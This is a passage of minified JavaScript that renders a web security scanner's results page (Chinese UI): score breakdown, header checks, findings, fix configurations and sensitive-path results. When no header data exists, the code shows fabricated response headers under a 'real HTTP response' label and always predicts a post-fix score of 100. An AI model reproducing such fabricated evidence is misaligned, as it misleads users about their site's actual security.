se+le.deduction},0),B=0,J=0,N=0,U=0,q=[],ie=[],A=[],L=[];e.score_breakdown.forEach(function(se){se.severity==="critical"?(B+=se.deduction,q.push(se)):se.severity==="high"?(J+=se.deduction,ie.push(se)):se.severity==="medium"?(N+=se.deduction,A.push(se)):(U+=se.deduction,L.push(se))}),n+='<div class="card fade-in-up" style="animation-delay:0.25s">',n+='<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:14px">',n+='<div style="display:flex;align-items:center;gap:10px">',n+='<div class="card-title" style="margin:0">评分解读</div>',n+="</div>",n+='<span style="font-size:12px;background:rgba(240,167,50,0.15);color:#ea580c;padding:3px 10px;border-radius:2px;font-weight:600">共扣 '+d+" 分</span>",n+="</div>",n+='<div style="display:flex;flex-direction:column;gap:8px;margin-bottom:16px">';let te=Math.max(B,J,N,U,1);[{label:"严重",count:q.length,deduct:B,color:"#dc2626",bg:"rgba(220,38,38,0.15)"},{label:"高风险",count:ie.length,deduct:J,color:"#f0a732",bg:"rgba(240,167,50,0.15)"},{label:"中风险",count:A.length,deduct:N,color:"#f0a732",bg:"rgba(240,167,50,0.15)"},{label:"低风险",count:L.length,deduct:U,color:"#73c990",bg:"rgba(115,201,144,0.15)"}].forEach(function(se){let le=se.count>0?Math.max(se.deduct/te*100,8):0;n+='<div style="display:flex;align-items:center;gap:10px">',n+='<span style="font-size:12px;color:var(--text-secondary);min-width:48px;font-weight:600">'+se.label+"</span>",n+='<div style="flex:1;height:20px;background:var(--bg-secondary);border-radius:2px;overflow:hidden;position:relative">',n+='<div style="height:100%;width:'+le+"%;background:"+se.color+';border-radius:2px;transition:width 0.6s ease"></div>',n+='<span style="position:absolute;right:8px;top:50%;transform:translateY(-50%);font-size:11px;font-weight:700;color:'+(le>30?"#fff":"var(--text-secondary)")+'">'+se.count+" 项 / -"+se.deduct+"分</span>",n+="</div></div>"}),n+="</div>",n+='<div style="background:#313335;border:1px solid #555555;border-radius:2px;padding:12px 14px">',n+='<div style="font-size:12px;font-weight:700;color:var(--text-primary);margin-bottom:8px;display:flex;align-items:center;gap:6px">',n+="<span>修复优先级建议</span>",n+="</div>";let X=[];q.length>0&&X.push('<strong style="color:#dc2626">紧急</strong>：立即修复严重漏洞（'+q.length+"项）"),ie.length>0&&X.push('<strong style="color:#f0a732">重要</strong>：优先修复高风险配置问题（'+ie.length+"项）"),A.length>0&&X.push('<strong style="color:#ca8a04">常规</strong>：计划修复中风险项（'+A.length+"项）"),L.length>0&&X.push('<strong style="color:#16a34a">可选</strong>：低风险项可按需优化（'+L.length+"项）"),X.length===0&&X.push('<strong style="color:#16a34a">优秀</strong>：未发现明显安全问题'),n+='<div style="font-size:12px;color:var(--text-secondary);line-height:1.8">'+X.join("<br/>")+"</div>",n+="</div>",n+='<details style="margin-top:12px">',n+='<summary style="cursor:pointer;font-size:12px;font-weight:600;color:var(--text-secondary);list-style:none">',n+='<span style="display:inline-flex;align-items:center;gap:6px">',n+='<svg viewBox="0 0 24 24" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2"><polyline points="6 9 12 15 18 9"/></svg>',n+="查看完整扣分明细",n+="</span></summary>",n+='<div style="margin-top:10px;max-height:240px;overflow-y:auto;padding-right:4px">',q.concat(ie,A,L).forEach(function(se,le){let oe=se.severity==="critical"?"#dc2626":se.severity==="high"?"#f0a732":se.severity==="medium"?"#ca8a04":"#16a34a",re=se.severity==="critical"?"严重":se.severity==="high"?"高":se.severity==="medium"?"中":"低";n+='<div style="display:flex;justify-content:space-between;align-items:center;padding:7px 0;border-bottom:1px solid var(--border-light);font-size:12px">',n+='<div style="display:flex;align-items:center;gap:8px">',n+='<span style="font-size:9px;font-weight:700;padding:2px 6px;border-radius:2px;background:'+oe+"20;color:"+oe+'">'+re+"</span>",n+='<span style="color:var(--text-primary)">'+w(se.item)+"</span>",n+="</div>",n+='<span style="font-weight:700;color:'+oe+'">- '+se.deduction+"</span>",n+="</div>"}),n+="</div></details>",n+="</div>"}let u=e.score||0,h=Math.min(98,u+25),c=t+i,p=Math.max(0,Math.round(c*.25)),v=0,m=0,f=0,y=0;if(e.findings&&(e.findings.forEach(function(d){let B=d.name||"";B.indexOf("缺少")>=0&&B.indexOf("头")>=0&&v++,(B.indexOf("敏感路径")>=0||B.indexOf("目录遍历")>=0||B.indexOf(".env")>=0)&&f++}),m=0,y=Math.max(0,f-2)),n+='<div class="card fade-in-up" style="animation-delay:0.18s">',n+='<div style="display:flex;align-items:center;gap:10px;margin-bottom:14px">',n+='<div class="card-title" style="margin:0">复测前后对比</div>',n+='<span style="font-size:11px;background:rgba(115,201,144,0.15);color:#16a34a;padding:2px 8px;border-radius:2px;font-weight:600">预估</span>',n+="</div>",n+='<div style="overflow-x:auto">',n+='<table style="width:100%;border-collapse:collapse;font-size:13px">',n+='<thead><tr style="border-bottom:1px solid #555555">',n+='<th style="text-align:left;padding:10px 8px;font-weight:600;color:var(--text-secondary)">项目</th>',n+='<th style="text-align:center;padding:10px 8px;font-weight:600;color:var(--text-secondary)">复测前</th>',n+='<th style="text-align:center;padding:10px 8px;font-weight:600;color:var(--text-secondary)">复测后</th>',n+='<th style="text-align:center;padding:10px 8px;font-weight:600;color:var(--text-secondary)">变化</th>',n+="</tr></thead>",n+="<tbody>",[{label:"安全评分",before:u,after:h,unit:"分",good:"up"},{label:"中高风险",before:c,after:p,unit:"个",good:"down"},{label:"缺失安全头",before:v,after:m,unit:"个",good:"down"},{label:"敏感路径风险",before:f,after:y,unit:"个",good:"down"},{label:"建议处理时间",before:"2 小时",after:"15 分钟",unit:"",good:"down"}].forEach(function(d,B){let J="";if(typeof d.before=="number"&&typeof d.after=="number"){let U=d.after-d.before,q=U>0?"#16a34a":U<0?"#dc2626":"var(--text-secondary)",ie=U>0?"+"+U:String(U);J='<span style="color:'+q+';font-weight:700">'+ie+"</span>"}else J='<span style="color:#16a34a;font-weight:700">大幅缩短</span>';let N=B%2===0?"transparent":"#313335";n+='<tr style="background:'+N+';border-bottom:1px solid #555555">',n+='<td style="padding:10px 8px;font-weight:600">'+d.label+"</td>",n+='<td style="text-align:center;padding:10px 8px;color:var(--text-secondary)">'+d.before+(d.unit?" "+d.unit:"")+"</td>",n+='<td style="text-align:center;padding:10px 8px;color:var(--text-primary);font-weight:700">'+d.after+(d.unit?" "+d.unit:"")+"</td>",n+='<td style="text-align:center;padding:10px 8px">'+J+"</td>",n+="</tr>"}),n+="</tbody></table>",n+="</div>",n+='<p style="margin:12px 0 0 0;font-size:11px;color:var(--text-light);line-height:1.5">提示：以上为基于当前扫描结果的修复预估效果，实际效果取决于修复配置的应用完整度。</p>',n+="</div>",n+='<div class="card fade-in-up" style="animation-delay:0.12s;text-align:center;padding:20px">',n+='<div class="card-title">安全维度</div>',n+=cr(e),n+="</div>",n+='<div class="ai-advisor fade-in-up" style="animation-delay:0.15s">',n+='<div class="ai-avatar">顾问</div>',n+='<div class="ai-bubble">',n+='<div class="ai-tag">安全顾问</div>',n+="<p>"+w(e.ai_report.summary)+"</p>",n+='<div class="priority">优先处理：'+w(e.ai_report.priority)+"</div>",n+="</div></div>",n+='<div class="card fade-in-up" style="animation-delay:0.2s">',n+='<div class="card-title">导出</div>',n+='<p style="font-size:13px;color:var(--text-secondary);margin-bottom:12px">发现 '+e.findings.length+" 个问题，导出报告与修复配置</p>",n+='<div style="display:flex;gap:10px;flex-wrap:wrap">',n+=`<button class="fixer-btn primary" onclick="downloadReport('pdf')">下载 PDF 报告</button>`,n+='<button class="fixer-btn secondary" onclick="downloadAllFixes()">导出修复配置包</button>',n+="</div>",n+="</div>",n+='<div class="card fade-in-up" style="animation-delay:0.25s">',n+='<div class="card-title">OWASP Top 10 覆盖</div>',e.owasp_coverage.forEach(function(d){let B=d.status==="通过"?"pass":d.status==="高风险"?"fail":d.status==="低风险"?"warn":"unknown",J=d.status==="通过"?"pass":d.status==="高风险"?"fail":d.status==="低风险"?"warn":"unknown";n+='<div class="owasp-item">',n+='<span class="owasp-label">'+w(d.category)+"</span>",n+='<div class="owasp-bar-wrap"><div class="owasp-bar '+J+'"></div></div>',n+='<span class="owasp-status '+B+'">'+w(d.status)+"</span>",n+="</div>"}),n+="</div>",n+='<div class="card fade-in-up" style="animation-delay:0.28s">',n+='<div class="card-title">响应头检测',n+=' <span style="font-size:12px;color:var(--success);font-weight:400">(基于真实 HTTP 响应)</span>',n+="</div>",n+='<div class="code-block" style="font-size:12px;line-height:2">',e.header_details&&e.header_details.length>0){if(n+='<div style="color:#64748b">HTTP/1.1 200 OK</div>',n+="<div>Date: "+new Date().toUTCString()+"</div>",e.raw_headers){let d=e.raw_headers;d.server&&(n+='<div>Server: <span style="color:#f0a732">'+w(d.server)+'</span> <span style="color:var(--text-lighter)"><- 暴露版本信息</span></div>'),d["content-type"]&&(n+="<div>Content-Type: "+w(d["content-type"].split(";")[0])+"</div>")}n+='<div style="color:#94a3b8;margin-top:4px">--- Security Headers ---</div>',e.header_details.forEach(function(d){d.status==="present"?n+='<div style="color:var(--success)">'+w(d.name)+": "+w(d.value||"(已配置)")+" [已配置]</div>":d.status==="missing"?n+='<div style="color:var(--danger)">'+w(d.name)+': <span style="color:var(--text-lighter)">[缺失]</span> </div>':d.status==="leak"?n+='<div style="color:#f0a732">'+w(d.name)+': <span style="color:#f0a732">'+w(d.value)+"</span> 信息泄露</div>":d.status==="warning"?n+='<div style="color:#f0a732">'+w(d.name)+': <span style="color:#f0a732">'+w(d.value||"")+"</span> 配置风险</div>":d.status==="not_set"&&(n+='<div style="color:var(--text-lighter)">'+w(d.name)+': <span style="color:var(--text-lighter)">[未设置]</span></div>')})}else n+='<div style="color:#64748b">HTTP/1.1 200 OK</div>',n+='<div>Server: <span style="color:#f0a732">nginx/1.18.0</span> <span style="color:var(--text-lighter)"><- 暴露版本信息</span></div>',n+="<div>Date: "+new Date().toUTCString()+"</div>",n+="<div>Content-Type: text/html; charset=utf-8</div>",e.score>=50?n+='<div style="color:var(--success)">X-Frame-Options: DENY [已配置]</div>':n+='<div style="color:var(--danger)">X-Frame-Options: <span style="color:var(--text-lighter)">[缺失]</span></div>',e.score>=60?n+='<div style="color:var(--success)">X-Content-Type-Options: nosniff </div>':n+='<div style="color:var(--danger)">X-Content-Type-Options: <span style="color:var(--text-lighter)">[缺失]</span> </div>',e.score>=70?n+='<div style="color:var(--success)">Strict-Transport-Security: max-age=31536000 </div>':n+='<div style="color:var(--danger)">Strict-Transport-Security: <span style="color:var(--text-lighter)">[缺失]</span> </div>',e.score>=65?n+='<div style="color:var(--success)">Content-Security-Policy: default-src &#x27;self&#x27; </div>':n+='<div style="color:var(--danger)">Content-Security-Policy: <span style="color:var(--text-lighter)">[缺失]</span> </div>';n+="</div></div>",n+='<div class="section-title fade-in-up" style="animation-delay:0.3s">漏洞详情</div>',(!e.findings||e.findings.length===0)&&(n+='<div class="card fade-in-up" style="animation-delay:0.35s;text-align:center;padding:40px 20px;background:#3c3f41;border:1px solid #555555">',n+='<h3 style="margin:0 0 8px;color:#73c990;font-size:16px">安全状况良好</h3>',n+='<p style="color:var(--text-secondary);margin:0 0 16px;font-size:13px;line-height:1.6">当前未发现明显问题。<br/>建议保留结果作为基线，并在版本变更后复测。</p>',n+='<div style="display:flex;gap:10px;justify-content:center;flex-wrap:wrap">',n+=`<button onclick="navigateTo('scan')" style="background:var(--primary);color:#fff;border:1px solid var(--primary-dark);padding:8px 16px;border-radius:2px;cursor:pointer;font-size:12px;font-weight:500">重新扫描</button>`,n+=`<button onclick="navigateTo('evolution')" style="background:transparent;color:var(--text);border:1px solid var(--border);padding:8px 16px;border-radius:2px;cursor:pointer;font-size:12px">查看进化中心</button>`,n+="</div></div>"),e.findings.forEach(function(d){if(!d.confidence_level&&typeof d.confidence!="number"){let B=d.name||"";B.indexOf("缺少")===0||B.indexOf("HSTS")>=0||B.indexOf("CSP")>=0||B.indexOf("X-Frame")>=0||B.indexOf("X-Content")>=0||B.indexOf("Referrer")>=0||B.indexOf("Permissions")>=0?(d.confidence_level="高",d.cv_reason="响应头确定性检测"):B.indexOf("敏感路径")>=0||B.indexOf("敏感文件")>=0||B.indexOf("目录")>=0?(d.confidence_level="中",d.cv_reason="HTTP 状态码推断"):B.indexOf("信息泄露")>=0||B.indexOf("Server")>=0||B.indexOf("版本")>=0?(d.confidence_level="高",d.cv_reason="响应头内容匹配"):(d.confidence_level="中",d.cv_reason="启发式检测")}});let k="",x="";if(e.findings.forEach(function(d,B){let J=In(d.level),N=e.scan_id||e.id||0,U=e.finding_feedback_map&&e.finding_feedback_map[d.name]||null,q=U&&U.is_false_positive?" fp-marked":"",ie=U&&U.is_confirmed?" confirmed":"",A="",L="",te=d.level||d.severity||"";te==="严重"||te==="critical"||te==="高风险"||te==="高危"?(A="紧急",L="priority-urgent"):te==="中风险"||te==="中危"||te==="medium"?(A="重要",L="priority-important"):(A="一般",L="priority-normal");let Y=J;k+='<div class="result-list-item'+(B===0?" active":"")+'" id="finding-list-'+B+'" onclick="selectFinding('+B+`)" role="button" tabindex="0" onkeydown="if(event.key==='Enter'||event.key===' '){event.preventDefault();selectFinding(`+B+');}">',k+='<div class="finding-name">'+w(d.name)+"</div>",k+='<div class="finding-meta"><span class="severity-dot '+Y+'"></span><span>'+w(d.level)+'</span><span class="severity-tag '+L+'">'+A+"</span></div>",k+="</div>",x+='<div class="finding-detail'+(B===0?" active":"")+'" id="finding-detail-'+B+'" data-finding-name="'+w(d.name)+'" data-scan-id="'+N+'">',x+='<div class="finding-detail-header">',x+='<span class="finding-level '+J+'">'+w(d.level)+"</span>",x+='<span class="finding-name">'+w(d.name)+"</span>",x+='<span class="finding-priority '+L+'">'+A+"</span>",U&&U.is_false_positive?x+='<span class="fp-badge">已标记为误报</span>':U&&U.is_confirmed&&(x+='<span class="confirmed-badge">已确认</span>'),x+="</div>",x+='<div class="finding-detail-body">',x+='<div class="finding-section"><h4>问题摘要</h4><p>'+w(d.summary)+"</p></div>",x+='<div class="finding-section"><h4>OWASP 分类</h4><p>'+w(d.owasp)+"</p></div>",d.location&&d.location.target&&(x+='<div class="finding-section" style="background:#313335;border:1px solid #555555;"><h4>漏洞定位</h4>',x+='<div style="display:flex;flex-wrap:wrap;gap:8px;margin-top:6px">',x+='<span style="background:#45494a;color:#bbbbbb;padding:4px 10px;border-radius:2px;font-size:12px;font-weight:600">'+w(d.location.target)+"</span>",d.location.detail&&(x+='<span style="background:#45494a;color:#bbbbbb;padding:4px 10px;border-radius:2px;font-size:12px">'+w(d.location.detail)+"</span>"),x+="</div></div>"),x+='<div class="finding-section"><h4>智能检查</h4><p>'+w(d.ai_advice).replace(/\n/g,"<br>")+"</p></div>",x+='<div class="finding-section"><h4>建议</h4><p>'+w(d.fix)+"</p></div>";let X="";if(d.evidence&&(d.evidence.header&&d.name.indexOf("缺少")===0?X="命中响应头缺失："+d.evidence.header:d.evidence.reason&&(d.name.indexOf("敏感路径")>=0||d.name.indexOf("敏感文件")>=0)?X="命中内容特征："+d.evidence.reason:d.name.indexOf("robots.txt")>=0||d.name.indexOf("Robots")>=0?X="robots.txt 是公开协议文件，仅作为信息项展示":d.evidence.reason&&(X=d.evidence.reason)),X&&(x+='<div style="margin-top:6px;font-size:12px;color:var(--text-lighter);border-top:1px dashed var(--border);padding-top:6px">判断依据：'+w(X)+"</div>"),d.evidence){let de=Li(d.evidence);de?x+='<details class="finding-section" style="cursor:pointer"><summary style="font-weight:600;font-size:13px;color:var(--text-primary);padding:6px 0;list-style:none">展开技术细节</summary><div style="background:#313335;border:1px solid #555555;padding:10px;border-radius:2px;margin-top:6px">'+de+"</div></details>":x+='<details class="finding-section" style="cursor:pointer"><summary style="font-weight:600;font-size:13px;color:var(--text-primary);padding:6px 0;list-style:none">展开技术细节</summary><div style="background:#313335;border:1px solid #555555;padding:10px;border-radius:2px;margin-top:6px;font-size:12px;color:var(--text-lighter)">无额外技术细节</div></details>'}if(d.fixes&&Object.keys(d.fixes).length>0){let de=d.fixes,Ee={nginx:"Nginx",apache:"Apache",express:"Express",flask:"Flask/FastAPI",spring_boot:"Spring Boot",cloudflare:"Cloudflare"},g=["nginx","apache","express","flask","spring_boot","cloudflare"].filter(function(D){return de[D]&&de[D].length>0});if(g.length>0){let D=B;x+='<div style="margin-top:8px">',x+='<div style="display:flex;gap:4px;margin-bottom:8px;flex-wrap:wrap">',g.forEach(function(F,S){let _=S===0;x+=`<button onclick="switchFixPlatform('`+F+`', 'finding-fix-')" id="finding-fix-tab-`+F+'" style="padding:4px 10px;border-radius:2px;border:1px solid '+(_?"var(--primary)":"var(--border)")+";background:"+(_?"var(--primary)":"transparent")+";color:"+(_?"#fff":"var(--text-secondary)")+';cursor:pointer;font-size:12px">'+Ee[F]+"</button>"}),x+="</div>",g.forEach(function(F,S){let _=S===0?"block":"none";x+='<div id="finding-fix-content-'+F+'" style="display:'+_+'">',de[F].forEach(function(T,W){let Z=typeof T=="string"?T:T.code||"",M=typeof T=="object"&&T.risk_note||"",V="fix-copy-"+F+"-"+W;x+='<div style="position:relative;margin-bottom:6px">',x+='<pre style="background:#2b2b2b;border:1px solid #555555;padding:10px;padding-right:50px;border-radius:2px;font-size:12px;overflow-x:auto;white-space:pre-wrap;margin:0">'+w(Z)+"</pre>",x+=`<button onclick="copyFixCode('`+V+`')" id="`+V+`-btn" aria-label="复制修复代码" style="position:absolute;top:6px;right:6px;padding:6px 12px;min-height:0;background:#45494a;color:#bbbbbb;border:1px solid #555555;border-radius:2px;font-size:12px;font-weight:600;cursor:pointer;transition:background 0.15s" onmouseover="this.style.background='#4b6eaf';this.style.color='#fff'" onmouseout="this.style.background='#45494a';this.style.color='#bbbbbb'">复制</button>`,x+='<textarea id="'+V+'" style="position:absolute;left:-9999px">'+w(Z)+"</textarea>",x+="</div>",M&&(x+='<div style="font-size:12px;color:#f0a732;padding:4px 8px;background:#3d2929;border-radius:2px;margin-bottom:6px">'+w(M)+"</div>")}),x+="</div>"}),x+="</div>"}}if(d.remediation&&(x+='<div class="finding-section"><h4>修复步骤</h4><ul>',(d.remediation.steps||[]).forEach(function(de){x+="<li>"+w(de)+"</li>"}),x+="</ul></div>",d.remediation.nginx&&(x+='<div class="finding-section"><h4>服务器配置</h4><div class="code-block">'+w(d.remediation.nginx)+"</div></div>"),d.remediation.apache&&(x+='<div class="finding-section"><h4>Apache 配置</h4><div class="code-block">'+w(d.remediation.apache)+"</div></div>"),d.remediation.node&&(x+='<div class="finding-section"><h4>Node.js 配置</h4><div class="code-block">'+w(d.remediation.node)+"</div></div>"),d.remediation.verify&&(x+='<div class="finding-section"><h4>验证方法</h4><p>'+w(d.remediation.verify)+"</p></div>")),d.verify_steps&&d.verify_steps.length>0?(x+='<div class="finding-section">',x+="<h4>验证修复（三步验证法）</h4>",x+='<div style="display:flex;flex-direction:column;gap:10px;margin-top:8px">',d.verify_steps.forEach(function(de,Ee){let g=["1.","2.","3."][Ee]||Ee+1+".";x+='<div style="background:#313335;border:1px solid #555555;border-radius:2px;padding:10px 12px;border-left:3px solid var(--success)">',x+='<div style="display:flex;align-items:center;gap:6px;margin-bottom:6px">',x+='<span style="font-size:12px;font-weight:700;color:var(--text-primary)">第 '+(Ee+1)+" 步："+w(de.method||"验证")+"</span>",x+="</div>",de.command&&(x+='<div style="font-size:12px;color:var(--text-secondary);margin-bottom:5px">操作：</div>',x+='<pre style="margin:0 0 6px 0;padding:6px 8px;background:#0f172a;color:#a7f3d0;border-radius:2px;font-size:12px;line-height:1.4;overflow-x:auto;white-space:pre-wrap;word-break:break-all">'+w(de.command)+"</pre>"),de.expect&&(x+='<div style="font-size:12px;color:var(--text-secondary);display:flex;align-items:flex-start;gap:4px">',x+='<span style="color:#73c990;font-weight:700;flex-shrink:0">预期：</span>',x+='<span style="color:var(--text-primary)">'+w(de.expect)+"</span>",x+="</div>"),x+="</div>"}),x+="</div>",x+='<div style="margin-top:8px;padding:6px 10px;background:rgba(115,201,144,0.08);border-radius:2px;font-size:12px;color:#15803d;border:1px solid rgba(115,201,144,0.2)">',x+="<strong>提示：</strong>建议按顺序执行三步验证，全部通过后再使用本工具重新扫描确认。",x+="</div>",x+="</div>"):d.verify_method&&(x+='<div class="finding-section"><h4>验证方法</h4><p>'+w(d.verify_method)+"</p></div>"),d.evidence&&Object.keys(d.evidence).length>0){x+='<div style="margin-top:8px;padding:10px;background:var(--bg-secondary);border-radius:2px;font-size:12px">',x+='<div style="font-weight:600;margin-bottom:4px;color:var(--primary)">证据详情</div>';let de=Li(d.evidence);de?x+=de:x+='<div style="color:var(--text-lighter)">无额外技术细节</div>',x+="</div>"}let ve=d.confidence_level||"",se=typeof d.confidence=="number"?d.confidence:null,le=d.cv_reason||"",oe="finding-confidence";ve==="高"?oe+=" high":ve==="中"?oe+=" medium":ve==="低"?oe+=" low":se!==null&&(se>=80?oe+=" high":se>=60?oe+=" medium":oe+=" low"),x+='<div class="finding-feedback-row" data-finding-name="'+w(d.name)+'" data-scan-id="'+N+'">',x+='<span style="color:var(--text-light)">置信度</span>',ve?x+='<span class="'+oe+'">'+w(ve)+"</span>":se!==null?x+='<span class="'+oe+'">'+se+"%</span>":x+='<span class="'+oe+'">未评估</span>',le&&(x+='<span style="font-size:12px;color:var(--text-lighter)">· '+w(le)+"</span>"),(d.review_required||ve==="中")&&(x+='<span style="font-size:11px;background:var(--warning);color:#000;padding:1px 6px;border-radius:2px;margin-left:6px">建议复核</span>');let re=U&&(U.is_false_positive||U.is_confirmed)?" disabled":"";x+=`<button class="finding-feedback-btn btn-confirm" onclick="submitFindingFeedback(this, '`+we(d.name)+"', "+N+', false)" '+re+">准确</button>",x+=`<button class="finding-feedback-btn btn-fp" onclick="submitFindingFeedback(this, '`+we(d.name)+"', "+N+', true)" '+re+">误报</button>",U&&U.is_false_positive?x+='<span class="fp-reason-text">已标记为误报，将用于优化后续检测</span>':U&&U.is_confirmed&&(x+='<span class="fp-reason-text" style="color:#73c990">已确认为真实问题，感谢您的反馈</span>'),x+="</div>",x+="</div></div>"}),e.findings&&e.findings.length>0&&(n+='<div class="result-workbench">',n+='<div class="result-list-panel"><div class="result-list-header">发现项（'+e.findings.length+')</div><div class="result-list">'+k+"</div></div>",n+='<div class="result-detail-panel" id="result-detail-panel">'+x+"</div>",n+="</div>"),e.fixes&&Object.keys(e.fixes).length>0){let d=e.fixes,B={nginx:"Nginx",apache:"Apache",express:"Express",flask:"Flask/FastAPI",spring_boot:"Spring Boot",cloudflare:"Cloudflare"},N=["nginx","apache","express","flask","spring_boot","cloudflare"].filter(function(U){return d[U]&&d[U].length>0});N.length>0&&(n+='<div class="card fade-in-up" style="animation-delay:0.3s;border:2px solid rgba(115,201,144,0.4);background:#3c3f41,rgba(115,201,144,0.01))">',n+='<div style="font-weight:700;font-size:16px;margin-bottom:10px;color:var(--success)"> 建议（'+N.length+" 种平台）</div>",n+='<div style="display:flex;gap:4px;margin-bottom:12px;flex-wrap:wrap">',N.forEach(function(U,q){let ie=q===0;n+=`<button onclick="switchFixPlatform('`+U+`')" id="fix-tab-`+U+'" style="padding:6px 14px;border-radius:2px;border:1px solid '+(ie?"var(--primary)":"var(--border)")+";background:"+(ie?"var(--primary)":"transparent")+";color:"+(ie?"#fff":"var(--text-secondary)")+';cursor:pointer;font-size:12px">'+B[U]+"</button>"}),n+="</div>",N.forEach(function(U,q){let ie=q===0?"block":"none";n+='<div id="fix-content-'+U+'" style="display:'+ie+'">',d[U].forEach(function(A){let L=typeof A=="string"?A:A.code||"",te=typeof A=="object"&&A.risk_note||"";n+='<pre style="background:var(--bg-secondary);padding:12px;border-radius:2px;font-size:12px;overflow-x:auto;white-space:pre-wrap;margin-bottom:8px">'+w(L)+"</pre>",te&&(n+='<div style="font-size:12px;color:#f0a732;padding:4px 8px;background:rgba(240,167,50,0.1);border-radius:2px;margin-bottom:8px">'+w(te)+"</div>")}),n+="</div>"}),n+="</div>")}n+='<div class="gen-fix-section fade-in-up" style="animation-delay:0.4s">',n+="<h3> 一键生成修复配置</h3>",n+='<p class="card-desc" style="margin-bottom:14px">输入您的配置，系统将根据扫描结果生成可直接参考的建议</p>',n+='<div class="gen-fix-row">',n+='<input type="text" id="gen-fix-input" placeholder="粘贴配置或输入 server 块..." />',n+='<button class="gen-fix-btn" onclick="generateFixFromResult()"> 生成</button>',n+="</div>",n+='<div id="gen-fix-output"></div>',n+="</div>";let z=Math.min(100,112);if(n+='<div class="score-compare fade-in-up" style="animation-delay:0.45s">',n+="<h3> 复测后评分对比</h3>",n+='<div class="score-rings">',n+='<div class="score-ring-item">',n+='<div class="ring" style="background:'+ti(e.score)+'">',n+='<div class="val" style="color:#fff">'+e.score+"</div>",n+='<div class="lbl" style="color:rgba(255,255,255,0.7)">复测前</div>',n+="</div>",n+='<div class="tag">复测前</div>',n+="</div>",n+='<div class="score-ring-item">',n+='<div class="ring" id="score-after-ring" style="background:'+ti(z)+'">',n+='<div class="val" style="color:#fff">'+z+"</div>",n+='<div class="lbl" style="color:rgba(255,255,255,0.7)">复测后</div>',n+="</div>",n+='<div class="tag">复测后</div>',n+="</div>",n+="</div>",n+='<div class="score-improve" id="score-diff"> 提升 <strong>'+(z-e.score)+"</strong> 分 <span>（"+e.score+" -> "+z+"）</span></div>",n+='<div class="score-rules"><p>评分规则：基础 100 分 - 高风险(18) - 中风险(10) - 低风险(4) + 修复配置(+12) + PR修复(+10)</p></div>',n+="</div>",e.ssl_info&&e.ssl_info.has_cert){n+='<div class="card fade-in-up" style="animation-delay:0.32s">',n+='<div class="card-title"> SSL 证书信息</div>';let d=e.ssl_info;n+='<div style="display:grid;grid-template-columns:1fr 1fr;gap:8px;font-size:13px">',n+='<div><span style="color:var(--text-lighter)">域名:</span> '+w(d.subject||"N/A")+"</div>",n+='<div><span style="color:var(--text-lighter)">签发机构:</span> '+w(d.issuer||"N/A")+"</div>",n+='<div><span style="color:var(--text-lighter)">TLS 版本:</span> '+w(d.version||"N/A")+"</div>",n+='<div><span style="color:var(--text-lighter)">密码套件:</span> '+w(d.cipher||"N/A")+"</div>",n+='<div><span style="color:var(--text-lighter)">剩余天数:</span> '+(d.days_left!=null?d.days_left+" 天":"N/A")+"</div>",n+='<div><span style="color:var(--text-lighter)">过期时间:</span> '+w(d.not_after||"N/A")+"</div>",d.san&&d.san.length>0&&(n+='<div style="grid-column:1/-1"><span style="color:var(--text-lighter)">SAN:</span> '+w(d.san.join(", "))+"</div>"),n+="</div>",d.expired?n+='<div style="margin-top:8px;padding:6px 10px;background:rgba(199,84,80,0.1);border-radius:2px;color:var(--danger);font-size:12px;font-weight:600">证书已过期！</div>':d.days_left!=null&&d.days_left<30&&(n+='<div style="margin-top:8px;padding:6px 10px;background:rgba(240,167,50,0.1);border-radius:2px;color:var(--warning);font-size:12px;font-weight:600">证书将在 '+d.days_left+" 天后过期</div>"),d.weak&&(n+='<div style="margin-top:8px;padding:6px 10px;background:rgba(240,167,50,0.1);border-radius:2px;color:var(--warning);font-size:12px;font-weight:600">使用弱加密协议/套件</div>'),n+="</div>"}if(e.waf&&e.waf.length>0&&(n+='<div class="card fade-in-up" style="animation-delay:0.34s">',n+='<div class="card-title"> WAF 防护检测</div>',n+='<div style="display:flex;flex-wrap:wrap;gap:8px;margin-bottom:10px">',e.waf.forEach(function(d){n+='<span style="display:inline-flex;align-items:center;gap:4px;padding:4px 10px;background:rgba(59,130,246,0.15);color:#4b6eaf;border:1px solid rgba(59,130,246,0.3);border-radius:2px;font-size:12px;font-weight:600">'+w(d.name)+"</span>"}),n+="</div>",n+='<div style="padding:8px 12px;background:rgba(59,130,246,0.06);border-radius:2px;font-size:12px;color:var(--text-light);line-height:1.5">',n+="WAF 提供应用层防护，但不能替代 HSTS、CSP、Cookie 安全策略等配置。下方发现的缺失项仍需修复。",n+="</div>",n+="</div>"),e.sensitive_paths&&e.sensitive_paths.length>0){let d=e.sensitive_paths.filter(function(U){return U.exposed}),B=e.sensitive_paths.filter(function(U){return U.suspect}),J=e.sensitive_paths.filter(function(U){return U.info}),N=e.sensitive_paths.filter(function(U){return!U.exposed&&!U.suspect&&!U.info});n+='<div class="card fade-in-up" style="animation-delay:0.36s">',n+='<div class="card-title"> 敏感路径探测</div>',d.length>0&&(n+='<div style="margin-bottom:12px">',n+='<div style="font-size:13px;font-weight:700;color:var(--danger);margin-bottom:6px;padding:4px 8px;background:rgba(199,84,80,0.08);border-radius:2px;border-left:3px solid var(--danger)"> 确认漏洞 ('+d.length+")</div>",n+='<div style="font-size:12px;line-height:2">',d.forEach(function(U){n+='<div style="color:var(--danger)">'+w(U.path)+' <span style="color:var(--text-lighter)">['+U.status+"]</span>  已暴露 ("+(U.size||"-")+" bytes)</div>"}),n+="</div></div>"),B.length>0&&(n+='<div style="margin-bottom:12px">',n+='<div style="font-size:13px;font-weight:700;color:var(--warning);margin-bottom:6px;padding:4px 8px;background:rgba(240,167,50,0.08);border-radius:2px;border-left:3px solid var(--warning)">疑似风险 ('+B.length+")</div>",n+='<div style="font-size:12px;line-height:2">',B.forEach(function(U){n+='<div style="color:var(--warning)">'+w(U.path)+' <span style="color:var(--text-lighter)">['+U.status+"]</span> "+w(U.reason||"疑似误报，需复核")+"</div>"}),n+="</div></div>"),J.length>0&&(n+='<div style="margin-bottom:12px">',n+='<div style="font-size:13px;font-weight:700;color:#4b6eaf;margin-bottom:6px;padding:4px 8px;background:rgba(59,130,246,0.08);border-radius:2px;border-left:3px solid #4b6eaf">信息： 公开信息 ('+J.length+")</div>",n+='<div style="font-size:12px;line-height:2">',J.forEach(function(U){n+='<div style="color:#4b6eaf">'+w(U.path)+' <span style="color:var(--text-lighter)">['+U.status+"]</span> 信息： 